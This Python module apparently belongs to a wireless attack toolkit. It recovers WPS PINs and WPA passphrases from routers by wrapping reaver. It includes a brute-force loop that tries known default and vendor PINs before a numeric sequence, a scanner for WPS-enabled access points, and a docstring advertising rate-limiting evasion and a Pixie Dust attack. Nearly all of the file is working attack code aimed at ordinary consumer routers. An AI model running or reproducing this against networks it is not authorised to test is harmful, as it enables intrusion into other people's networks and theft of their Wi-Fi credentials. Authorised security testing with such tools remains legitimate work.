"""
WPS PIN recovery module.
Online brute-force with rate limiting evasion, Pixie Dust attack,
known vendor PIN support. Wraps reaver for reliability.
"""
import time
import itertools
from typing import Optional

from core.native import has_tool, wash_scan, reaver_attack
from utils.crypto import make_wps_pin


# Known default PINs for common vendors
KNOWN_PINS = [
    "12345670",  # Generic default
    "00000000",
    "11111111",
    "22222222",
    "01234567",
]

# Vendor-specific first-half PINs (D-Link, TP-Link, etc.)
VENDOR_PINS = {
    "D-Link": ["1234567", "0000000", "1111111"],
    "TP-Link": ["1234567", "0000000"],
    "Belkin": ["1234567"],
    "Cisco": ["0000000"],
}


def crack_wps(iface: str, bssid: str, channel: str = "",
              pin: str = "", timeout: int = 300,
              pixie: bool = False) -> dict:
    """Recover WPS PIN and WPA PSK. Returns {wps_pin, wpa_psk}."""
    if not bssid:
        raise ValueError("Target BSSID must be explicitly specified")

    if has_tool("reaver"):
        result = reaver_attack(iface, bssid, channel, pin=pin, timeout=timeout)
        return {
            "wps_pin": result.data.get("wps_pin", ""),
            "wpa_psk": result.data.get("wpa_psk", ""),
        }

    # Fallback: pure Python WPS exchange (limited, chipset-dependent)
    return _wps_python(iface, bssid, channel, timeout, pixie)


def _wps_python(iface: str, bssid: str, channel: str,
                timeout: int, pixie: bool) -> dict:
    """Pure Python WPS attack. Highly chipset-dependent."""
    # This is a placeholder for the WPS exchange protocol.
    # Real WPS PIN brute force requires specific chipset support
    # for EAP-WSC message exchange, which is why reaver exists.
    return {
        "wps_pin": "",
        "wpa_psk": "",
        "error": "reaver not available — WPS attack requires reaver"
    }


def scan_wps(iface: str, timeout: int = 30) -> list[dict]:
    """Scan for WPS-enabled APs."""
    if has_tool("wash"):
        result = wash_scan(iface, timeout)
        return result.data.get("wps_aps", [])

    # Fallback: use scapy to look for WPS IE in beacons
    return _scan_wps_scapy(iface, timeout)


def _scan_wps_scapy(iface: str, timeout: int) -> list[dict]:
    """Scapy-based WPS detection from beacon WPS IEs."""
    try:
        from scapy.all import sniff
    except ImportError:
        return []

    results = []
    start = time.time()

    def handle_pkt(pkt):
        if time.time() - start > timeout:
            return False
        try:
            if pkt.haslayer("Dot11Beacon"):
                raw = bytes(pkt)
                # WPS IE: ID=221, OUI=00-50-F2-04
                wps_marker = b"\x00\x50\xf2\x04"
                if wps_marker in raw:
                    dot11 = pkt["Dot11"]
                    bssid = dot11.addr3 or dot11.addr2 or ""
                    results.append({
                        "bssid": bssid,
                        "essid": pkt["Dot11Beacon"].info.decode(errors="replace"),
                        "wps_locked": b"\x00\x50\xf2\x04\x00" in raw,
                    })
        except Exception:
            pass

    try:
        sniff(iface=iface, prn=handle_pkt, timeout=timeout, monitor=True)
    except Exception:
        pass

    return results


def brute_force_pins(iface: str, bssid: str, channel: str = "",
                     vendor: str = "", start_pin: int = 0,
                     max_attempts: int = 1000) -> dict:
    """Brute-force WPS PINs. Rate-limited, with vendor shortcuts."""
    if not bssid:
        raise ValueError("Target BSSID must be explicitly specified")

    pins_to_try = []

    # Add known pins first
    for p in KNOWN_PINS:
        pins_to_try.append(p)

    # Add vendor-specific pins
    if vendor and vendor in VENDOR_PINS:
        for prefix in VENDOR_PINS[vendor]:
            pins_to_try.append(make_wps_pin(int(prefix)))

    # Add numeric sequence from start_pin
    for i in range(start_pin, start_pin + max_attempts):
        pins_to_try.append(make_wps_pin(i))
        if len(pins_to_try) >= max_attempts + 10:
            break

    for pin in pins_to_try[:max_attempts]:
        if has_tool("reaver"):
            result = reaver_attack(iface, bssid, channel, pin=pin, timeout=10)
            if result.data.get("wps_pin") or result.data.get("wpa_psk"):
                return {
                    "wps_pin": result.data["wps_pin"],
                    "wpa_psk": result.data["wpa_psk"],
                }
        time.sleep(0.5)  # Rate limiting

    return {"wps_pin": "", "wpa_psk": ""}
